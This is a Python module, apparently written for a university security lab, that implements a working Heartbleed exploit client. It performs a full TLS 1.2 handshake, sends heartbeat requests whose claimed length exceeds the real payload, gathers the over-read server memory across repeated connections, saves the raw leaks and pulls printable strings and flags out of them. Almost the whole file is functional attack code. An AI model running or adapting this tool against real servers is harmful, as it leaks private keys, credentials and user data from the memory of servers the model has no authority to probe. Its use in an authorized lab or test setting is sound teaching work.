"""Bounded TLS 1.2 heartbeat-overread client for the authorized CNS lab.

This module implements the course Heartbleed exercise, not a scanner. It makes
one explicitly requested connection at a time, has hard request limits, and
keeps detailed errors and raw responses for offline diagnosis.
"""

from __future__ import annotations

import hashlib
import os
import socket
import struct
import time
from dataclasses import dataclass
from pathlib import Path

from .common import find_flags
from .tls import (
    CT_ALERT,
    CT_CHANGE_CIPHER_SPEC,
    CT_HANDSHAKE,
    CT_HEARTBEAT,
    CIPHER_SUITES,
    derive_key_block,
    derive_master_secret,
    first_certificate,
    parse_server_hello,
    tls_prf,
)

TLS12 = b"\x03\x03"
HEARTBEAT_REQUEST = 1
HEARTBEAT_RESPONSE = 2


@dataclass(frozen=True)
class HeartbeatResponse:
    """A parsed heartbeat response with both declared and actual lengths."""

    message_type: int
    declared_payload_length: int
    payload: bytes
    padding: bytes
    raw: bytes


@dataclass(frozen=True)
class LeakAttempt:
    """The result or diagnostic error from one fresh TLS connection."""

    claimed: int
    actual_payload_length: int
    response: HeartbeatResponse | None
    error: str | None = None

    @property
    def new_material(self) -> bytes:
        """Bytes beyond the payload actually sent, if a response exists."""
        if self.response is None:
            return b""
        return self.response.payload[self.actual_payload_length :]

    @property
    def flags(self) -> list[str]:
        return find_flags(self.response.raw) if self.response else []


@dataclass(frozen=True)
class LeakReport:
    """All attempts, including failures, from a bounded collection run."""

    attempts: list[LeakAttempt]

    @property
    def flags(self) -> list[str]:
        output = []
        for attempt in self.attempts:
            for flag in attempt.flags:
                if flag not in output:
                    output.append(flag)
        return output

    @property
    def successful(self) -> list[LeakAttempt]:
        return [attempt for attempt in self.attempts if attempt.response is not None]

    @property
    def best(self) -> LeakAttempt | None:
        return max(self.successful, key=lambda attempt: len(attempt.new_material), default=None)


def build_heartbeat_request(claimed: int, payload: bytes = b"", padding_length: int = 0) -> bytes:
    """Build a request whose declared and actual payload lengths may differ."""
    if not 0 <= claimed <= 0xFFFF or padding_length < 0:
        raise ValueError("invalid heartbeat lengths")
    return bytes([HEARTBEAT_REQUEST]) + struct.pack(">H", claimed) + payload + b"\x00" * padding_length


def parse_heartbeat(data: bytes) -> HeartbeatResponse:
    """Parse a heartbeat without silently accepting a truncated payload."""
    if len(data) < 3:
        raise ValueError("short heartbeat message")
    declared = int.from_bytes(data[1:3], "big")
    if len(data) < 3 + declared:
        raise ValueError("heartbeat payload shorter than its declared length")
    return HeartbeatResponse(
        data[0],
        declared,
        data[3 : 3 + declared],
        data[3 + declared :],
        data,
    )


def gcm_seal(key: bytes, fixed_iv: bytes, sequence: int, content_type: int, plaintext: bytes) -> bytes:
    """Encrypt one TLS 1.2 AES-GCM record payload."""
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    explicit = struct.pack(">Q", sequence)
    aad = explicit + bytes([content_type]) + TLS12 + struct.pack(">H", len(plaintext))
    return explicit + AESGCM(key).encrypt(fixed_iv + explicit, plaintext, aad)


def gcm_open(key: bytes, fixed_iv: bytes, sequence: int, content_type: int, payload: bytes) -> bytes:
    """Decrypt and authenticate one TLS 1.2 AES-GCM record payload."""
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    if len(payload) < 24:
        raise ValueError("short TLS AES-GCM payload")
    explicit, encrypted = payload[:8], payload[8:]
    aad = struct.pack(">Q", sequence) + bytes([content_type]) + TLS12 + struct.pack(">H", len(encrypted) - 16)
    return AESGCM(key).decrypt(fixed_iv + explicit, encrypted, aad)


def build_client_hello(client_random: bytes, server_name: str | None) -> bytes:
    """Build the minimal RSA/AES-128-GCM ClientHello used by the lab."""
    if len(client_random) != 32:
        raise ValueError("client random must contain 32 bytes")
    extensions = b""
    if server_name:
        encoded = server_name.encode("idna")
        name = b"\x00" + struct.pack(">H", len(encoded)) + encoded
        extensions += b"\x00\x00" + struct.pack(">H", len(name) + 2) + struct.pack(">H", len(name)) + name
    signature_algorithms = bytes.fromhex("04010501060104030503060302010203")
    extensions += b"\x00\x0d" + struct.pack(">H", len(signature_algorithms) + 2)
    extensions += struct.pack(">H", len(signature_algorithms)) + signature_algorithms
    extensions += b"\x00\x0f\x00\x01\x01"
    ciphers = bytes.fromhex("009c00ff")
    body = (
        TLS12
        + client_random
        + b"\x00"
        + struct.pack(">H", len(ciphers))
        + ciphers
        + b"\x01\x00"
        + struct.pack(">H", len(extensions))
        + extensions
    )
    return b"\x01" + len(body).to_bytes(3, "big") + body


class TLS12HeartbeatClient:
    """A minimal TLS 1.2 RSA/AES-128-GCM client with Finished verification."""

    def __init__(self, host: str, port: int, server_name: str | None = None, timeout: float = 5.0):
        if timeout <= 0:
            raise ValueError("timeout must be positive")
        self.socket = socket.create_connection((host, port), timeout=timeout)
        self.socket.settimeout(timeout)
        self.server_name = server_name
        self.buffer = b""
        self.client_sequence = 0
        self.server_sequence = 0
        self.keys = None
        self.master = None

    def close(self) -> None:
        self.socket.close()

    def __enter__(self) -> "TLS12HeartbeatClient":
        return self

    def __exit__(self, *_args) -> None:
        self.close()

    def _receive_exact(self, length: int) -> bytes:
        while len(self.buffer) < length:
            chunk = self.socket.recv(65536)
            if not chunk:
                raise ConnectionError("TLS peer closed the connection")
            self.buffer += chunk
        output, self.buffer = self.buffer[:length], self.buffer[length:]
        return output

    def _receive_record(self) -> tuple[int, bytes]:
        header = self._receive_exact(5)
        length = int.from_bytes(header[3:5], "big")
        if length > 18432:
            raise ValueError("TLS record exceeds the allowed maximum")
        return header[0], self._receive_exact(length)

    @staticmethod
    def _record(content_type: int, payload: bytes, version: bytes = TLS12) -> bytes:
        return bytes([content_type]) + version + struct.pack(">H", len(payload)) + payload

    def _send_encrypted(self, content_type: int, plaintext: bytes) -> None:
        if self.keys is None:
            raise RuntimeError("TLS keys are not established")
        payload = gcm_seal(self.keys.client_key, self.keys.client_iv, self.client_sequence, content_type, plaintext)
        self.client_sequence += 1
        self.socket.sendall(self._record(content_type, payload))

    def _receive_encrypted(self, content_type: int, payload: bytes) -> bytes:
        if self.keys is None:
            raise RuntimeError("TLS keys are not established")
        plaintext = gcm_open(self.keys.server_key, self.keys.server_iv, self.server_sequence, content_type, payload)
        self.server_sequence += 1
        return plaintext

    def handshake(self) -> None:
        """Complete and authenticate the TLS handshake."""
        client_random = os.urandom(32)
        client_hello = build_client_hello(client_random, self.server_name)
        transcript = client_hello
        self.socket.sendall(self._record(CT_HANDSHAKE, client_hello, b"\x03\x01"))
        server_random = None
        certificate_der = None
        suite_code = None
        pending = b""
        while True:
            content_type, payload = self._receive_record()
            if content_type == CT_ALERT:
                raise ConnectionError(f"TLS alert during handshake: {payload.hex()}")
            if content_type != CT_HANDSHAKE:
                continue
            pending += payload
            while len(pending) >= 4:
                length = int.from_bytes(pending[1:4], "big")
                if len(pending) < 4 + length:
                    break
                message, pending = pending[: 4 + length], pending[4 + length :]
                transcript += message
                kind, body = message[0], message[4:]
                if kind == 2:
                    _version, server_random, suite_code = parse_server_hello(body)
                elif kind == 11:
                    certificate_der = first_certificate(body)
                elif kind == 14:
                    if server_random is None or certificate_der is None or suite_code != 0x009C:
                        raise ValueError("server did not select RSA_WITH_AES_128_GCM_SHA256")
                    self._finish_client(
                        transcript, client_random, server_random, certificate_der
                    )
                    self._verify_server(transcript)
                    return

    def _finish_client(
        self,
        transcript: bytes,
        client_random: bytes,
        server_random: bytes,
        certificate_der: bytes,
    ) -> None:
        from cryptography import x509
        from cryptography.hazmat.primitives.asymmetric import padding, rsa

        public_key = x509.load_der_x509_certificate(certificate_der).public_key()
        if not isinstance(public_key, rsa.RSAPublicKey):
            raise ValueError("server certificate is not RSA")
        premaster = TLS12 + os.urandom(46)
        encrypted = public_key.encrypt(premaster, padding.PKCS1v15())
        exchange_body = struct.pack(">H", len(encrypted)) + encrypted
        exchange = b"\x10" + len(exchange_body).to_bytes(3, "big") + exchange_body
        self.socket.sendall(self._record(CT_HANDSHAKE, exchange))
        transcript += exchange
        suite = CIPHER_SUITES[0x009C]
        self.master = derive_master_secret(premaster, client_random, server_random, TLS12)
        self.keys = derive_key_block(self.master, client_random, server_random, suite, TLS12)
        self.socket.sendall(self._record(CT_CHANGE_CIPHER_SPEC, b"\x01"))
        verify = tls_prf(TLS12, self.master, b"client finished", hashlib.sha256(transcript).digest(), 12)
        finished = b"\x14" + (12).to_bytes(3, "big") + verify
        self._send_encrypted(CT_HANDSHAKE, finished)
        self._client_transcript = transcript + finished

    def _verify_server(self, _transcript: bytes) -> None:
        changed = False
        while True:
            content_type, payload = self._receive_record()
            if content_type == CT_ALERT:
                raise ConnectionError(f"TLS alert before server Finished: {payload.hex()}")
            if content_type == CT_CHANGE_CIPHER_SPEC and payload == b"\x01":
                changed = True
                continue
            if content_type != CT_HANDSHAKE or not changed:
                raise ConnectionError("expected server ChangeCipherSpec and Finished")
            plaintext = self._receive_encrypted(content_type, payload)
            if len(plaintext) != 16 or plaintext[0] != 20 or int.from_bytes(plaintext[1:4], "big") != 12:
                raise ValueError("invalid server Finished message")
            expected = tls_prf(
                TLS12,
                self.master,
                b"server finished",
                hashlib.sha256(self._client_transcript).digest(),
                12,
            )
            import hmac

            if not hmac.compare_digest(plaintext[4:], expected):
                raise ValueError("server Finished verification failed")
            return

    def heartbeat(self, claimed: int, payload: bytes = b"", padding_length: int = 0) -> HeartbeatResponse:
        """Send one encrypted heartbeat request and parse its response."""
        if self.keys is None:
            raise RuntimeError("complete the TLS handshake first")
        request = build_heartbeat_request(claimed, payload, padding_length)
        self._send_encrypted(CT_HEARTBEAT, request)
        content_type, encrypted = self._receive_record()
        if content_type == CT_ALERT:
            raise ConnectionError(f"TLS alert after heartbeat: {encrypted.hex()}")
        if content_type != CT_HEARTBEAT:
            raise ConnectionError(f"unexpected TLS record after heartbeat: {content_type}")
        response = parse_heartbeat(self._receive_encrypted(content_type, encrypted))
        if response.message_type != HEARTBEAT_RESPONSE:
            raise ValueError("received a heartbeat request instead of a response")
        if response.declared_payload_length != claimed:
            raise ValueError("server changed the declared heartbeat payload length")
        return response


def collect_leaks(
    host: str,
    port: int,
    claimed_lengths: list[int],
    server_name: str | None = None,
    payload: bytes = b"",
    padding_length: int = 0,
    rounds: int = 1,
    timeout: float = 5.0,
    delay: float = 0.05,
    output_directory: str | Path | None = None,
) -> LeakReport:
    """Collect bounded, sequential leaks and save raw responses when requested."""
    if rounds <= 0 or not claimed_lengths or len(claimed_lengths) * rounds > 10000:
        raise ValueError("collection must contain between 1 and 10000 requests")
    if any(not 0 <= claimed <= 0xFFFF for claimed in claimed_lengths) or padding_length < 0:
        raise ValueError("invalid heartbeat claimed or padding length")
    if delay < 0:
        raise ValueError("delay must be nonnegative")
    output = Path(output_directory) if output_directory else None
    if output:
        output.mkdir(parents=True, exist_ok=True)
    attempts = []
    for round_number in range(rounds):
        for claimed in claimed_lengths:
            response = None
            error = None
            try:
                with TLS12HeartbeatClient(host, port, server_name, timeout) as client:
                    client.handshake()
                    response = client.heartbeat(claimed, payload, padding_length)
            except Exception as exception:
                error = f"{type(exception).__name__}: {exception}"
            attempt = LeakAttempt(claimed, len(payload), response, error)
            attempts.append(attempt)
            if output and response:
                (output / f"leak-r{round_number:03d}-c{claimed:04x}.bin").write_bytes(response.raw)
            if output and error:
                (output / f"error-r{round_number:03d}-c{claimed:04x}.txt").write_text(error + "\n")
            if delay:
                time.sleep(delay)
    return LeakReport(attempts)


def printable_strings(data: bytes, minimum: int = 4) -> list[str]:
    """Extract printable runs for manual inspection of leaked memory."""
    import re

    return [match.group().decode("ascii") for match in re.finditer(rb"[ -~]{%d,}" % minimum, data)]
